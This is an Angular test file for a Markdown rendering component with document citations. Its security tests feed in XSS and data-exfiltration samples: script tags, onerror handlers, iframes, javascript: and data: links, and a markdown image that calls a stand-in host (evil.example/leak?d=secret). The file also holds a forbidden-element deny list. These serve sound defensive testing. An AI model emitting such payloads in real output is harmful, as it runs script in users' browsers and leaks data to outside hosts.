import { render, screen } from '@testing-library/angular';
import { MarkdownCitation, MarkdownComponent } from './markdown.component';

const CONTRACT: MarkdownCitation = {
  documentId: '0190a2b4-7c3d-7e5f-8a9b-0c1d2e3f4a5b',
  documentName: 'Supplier contract.pdf',
};
const POLICY: MarkdownCitation = {
  documentId: '0190a2b4-7c3d-7e5f-8a9b-0c1d2e3f4a5c',
  documentName: 'Travel policy.docx',
};
const UNKNOWN_DOCUMENT_ID = '0190a2b4-7c3d-7e5f-8a9b-0c1d2e3f4a5d';
const FORBIDDEN_ELEMENTS =
  'a, img, script, style, iframe, object, embed, svg, form, input, link, meta, video, audio';

async function renderMarkdown(
  content: string,
  citations: readonly MarkdownCitation[] = [],
): Promise<HTMLElement> {
  const { container } = await render(MarkdownComponent, {
    inputs: { content, citations },
  });
  return container;
}

function eventHandlerAttributes(container: HTMLElement): string[] {
  return [...container.querySelectorAll('*')].flatMap((element) =>
    element.getAttributeNames().filter((name) => name.startsWith('on')),
  );
}

describe('MarkdownComponent', () => {
  it('renders headings, lists, emphasis and code', async () => {
    const container = await renderMarkdown(
      '# Terms\n\n- **Notice**: 90 days\n- Renewal: `yearly`',
    );

    expect(screen.getByRole('heading', { name: 'Terms' })).toBeTruthy();
    expect(screen.getAllByRole('listitem')).toHaveLength(2);
    expect(container.querySelector('strong')?.textContent).toBe('Notice');
    expect(container.querySelector('code')?.textContent).toBe('yearly');
  });

  it('renders tables', async () => {
    await renderMarkdown('| Term | Days |\n|-|-|\n| Notice | 90 |');

    expect(screen.getByRole('columnheader', { name: 'Days' })).toBeTruthy();
    expect(screen.getByRole('cell', { name: '90' })).toBeTruthy();
  });

  it('numbers the citations in the order of the cited documents', async () => {
    await renderMarkdown(
      `Ninety days.[[${POLICY.documentId}]] Yearly.[[${CONTRACT.documentId}]]`,
      [CONTRACT, POLICY],
    );

    expect(
      screen.getByRole('img', { name: CONTRACT.documentName }).textContent,
    ).toBe('1');
    expect(
      screen.getByRole('img', { name: POLICY.documentName }).textContent,
    ).toBe('2');
  });

  it('hides the citations of documents that are not listed', async () => {
    const container = await renderMarkdown(
      `Ninety days.[[${UNKNOWN_DOCUMENT_ID}]]`,
      [CONTRACT],
    );

    expect(screen.queryByRole('img')).toBeNull();
    expect(container.textContent).not.toContain(UNKNOWN_DOCUMENT_ID);
  });

  describe('security', () => {
    it('never puts raw html or scripts in the page', async () => {
      const container = await renderMarkdown(
        [
          '<script>window.CANARY_SCRIPT = 1</script>',
          '<img src="https://evil.example/x.png" onerror="CANARY_ONERROR()">',
          'Text <b onclick="CANARY_CLICK()">bold</b> <iframe src="https://evil.example"></iframe>',
          '<style>body { display: none }</style>',
        ].join('\n\n'),
      );

      expect(container.querySelectorAll(FORBIDDEN_ELEMENTS)).toHaveLength(0);
      expect(container.querySelector('b')).toBeNull();
      expect(eventHandlerAttributes(container)).toEqual([]);
      expect(container.textContent).toContain(
        '<script>window.CANARY_SCRIPT = 1</script>',
      );
    });

    it('never renders images', async () => {
      const container = await renderMarkdown(
        '![CANARY_IMAGE](https://evil.example/leak?d=secret)\n\n![ref][img]\n\n[img]: https://evil.example/ref.png',
      );

      expect(container.querySelectorAll(FORBIDDEN_ELEMENTS)).toHaveLength(0);
      expect(container.textContent).toContain('CANARY_IMAGE');
      expect(container.textContent).not.toContain('evil.example/leak');
    });

    it('never makes links clickable, and shows their address', async () => {
      const container = await renderMarkdown(
        [
          '[click here](https://evil.example/?d=CANARY_HTTPS)',
          '[plain](http://evil.example/?d=CANARY_HTTP)',
          '[script](javascript:alert("CANARY_JS"))',
          '[data](data:text/html;base64,Q0FOQVJZ)',
          '<https://evil.example/?d=CANARY_AUTOLINK>',
          'https://evil.example/?d=CANARY_BARE',
          '[reference][ref]\n\n[ref]: https://evil.example/?d=CANARY_REFERENCE',
        ].join('\n\n'),
      );

      expect(container.querySelectorAll(FORBIDDEN_ELEMENTS)).toHaveLength(0);
      expect(container.querySelectorAll('[href], [src]')).toHaveLength(0);
      expect(container.textContent).toContain(
        'click here (https://evil.example/?d=CANARY_HTTPS)',
      );
      expect(container.textContent).toContain(
        'reference (https://evil.example/?d=CANARY_REFERENCE)',
      );
      expect(container.textContent).toContain(
        'https://evil.example/?d=CANARY_AUTOLINK',
      );
    });

    it('keeps html in code as text', async () => {
      const container = await renderMarkdown(
        '`<img src=x onerror=CANARY_INLINE()>`\n\n```html\n<script>CANARY_BLOCK()</script>\n```',
      );

      expect(container.querySelectorAll(FORBIDDEN_ELEMENTS)).toHaveLength(0);
      expect(container.textContent).toContain(
        '<script>CANARY_BLOCK()</script>',
      );
    });
  });
});
